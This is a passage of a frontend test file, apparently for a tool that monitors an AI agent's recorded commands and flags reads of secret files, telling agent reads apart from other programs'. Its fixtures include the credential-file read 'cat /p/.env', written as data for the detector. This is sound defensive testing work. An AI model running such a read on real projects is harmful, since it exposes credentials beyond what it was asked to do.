  // The page that was found does not tell of this one, and it does not go on looking.
  await userEvent.click(box.getByRole("button", { name: /^lost/ }));
  expect(await box.findByText("The recording does not say which command it was.")).toBeInTheDocument();
  expect(readBack).toEqual([]);
});

test("older actions that were asked for stay, however much a busy agent adds", async () => {
  features = [];
  recordings = [{ ...running, id: "rec_p", lines: 3 }];
  bodies = { rec_p: [step(1, "one"), step(2, "two", long)] };
  await show();
  await screen.findByRole("button", { name: "Ran two" });
  await userEvent.click(screen.getByRole("button", { name: "Load more" }));
  await screen.findByRole("button", { name: "Ran one and two" });
  recordings = [{ ...running, id: "rec_p", lines: 9000, last_at: "2026-12-26T10:36:00Z" }];
  since = { rec_p: { body: `${step(3, "three")}\n`, next: null, end: 160 } };
  await tell("live", ["recordings"]);
  expect(await screen.findByRole("button", { name: "Ran 3 commands" })).toBeInTheDocument();
  expect(readOn).toEqual([["rec_p", 100]]);
});

test("a program that the page does not name is never told as the agent, nor the agent as that program", async () => {
  const file = "/p/.env";
  recordings = [
    {
      ...complete,
      id: "rec_p",
      secret_reads: [file],
      secret_others: [{ by: "Shop", reads: [file], tries: [], blocks: [] }],
    },
  ];
  bodies = { rec_p: [step(1, "one"), step(9, "nine", long)] };
  // `picked_up`, which names Shop, came before this page.
  about = () => ({
    body: `${jsonl([
      { t: 2e9, pid: 1, do: "start", child: 5 },
      { t: 2e9, pid: 5, do: "args", args: ["cat", file] },
      { t: 2e9, pid: 5, do: "secret_read", path: file, program: "cat" },
      { t: 3e9, pid: 9, do: "secret_read", linked: true, path: file, program: "shop-desktop" },
    ])}\n`,
    next: 1,
    end: 9,
    start: { body: begin },
  });
  await show();
  const box = within(await screen.findByRole("region", { name: "Secrets" }));
  await userEvent.click(box.getByRole("button", { name: /^1 secret read(?! by)/ }));
  const mine = await box.findByRole("list", { name: "Commands" });
  expect(within(mine).getAllByRole("listitem")).toHaveLength(1);
  expect(mine).toHaveTextContent("cat /p/.env");
  await userEvent.click(box.getByRole("button", { name: /^1 secret read by Shop/ }));
  await waitFor(() => expect(box.getAllByRole("list", { name: "Commands" })).toHaveLength(2));
  const shops = box.getAllByRole("list", { name: "Commands" }).find((l) => l !== mine)!;
  expect(within(shops).getAllByRole("listitem")).toHaveLength(1);
  expect(shops).not.toHaveTextContent("cat");
  expect(readBack).toEqual([]);
});

test("a program that began before the page goes by its name, and is no command to copy", async () => {
  recordings = [{ ...complete, id: "rec_p", secret_reads: ["/p/.env"] }];
  bodies = { rec_p: [step(1, "one"), step(9, "nine", long)] };
  const read = { t: 3e9, pid: 7, do: "secret_read", path: "/p/.env", program: "node" };
  about = () => ({ body: `${step(2, "two")}\n${JSON.stringify(read)}\n`, next: 1, end: 9, start: { body: begin } });
  await show();
  const box = within(await screen.findByRole("region", { name: "Secrets" }));
  await userEvent.click(box.getByRole("button", { name: /^1 secret read/ }));
  const list = await box.findByRole("list", { name: "Commands" });
  expect(list).toHaveTextContent(/^node, started earlier/);
  expect(within(list).queryByRole("button", { name: /Copy command/ })).not.toBeInTheDocument();
});

test("tells between which recordings nothing was recorded, and not in what a search found", async () => {
  recordings = [
    { ...complete, id: "rec_new", last_at: "2026-05-12T12:00:00Z" },
    { ...complete, id: "rec_old", last_at: "2026-05-12T08:00:00Z" },
  ];
  const ms = (time: string) => Date.parse(`2026-05-12T${time}Z`);
  pauses = [
    { from: ms("09:00:00"), to: ms("10:00:00") },
    { from: ms("13:00:00"), to: ms("14:00:00") },
    // Before all that is shown.
    { from: ms("07:00:00"), to: ms("07:30:00") },
  ];
  render(<Page go={() => {}} />);
  await waitFor(() => expect(screen.getAllByText("Locksmith was closed.", { exact: false })).toHaveLength(2));
  const rows = screen.getAllByRole("row").map((r) => /Not recorded/.test(r.textContent!));
  expect(rows).toEqual([false, true, false, true, false]);
  await userEvent.type(screen.getByRole("searchbox"), "a");
  await waitFor(() => expect(screen.queryByText(/Not recorded/)).not.toBeInTheDocument());
});
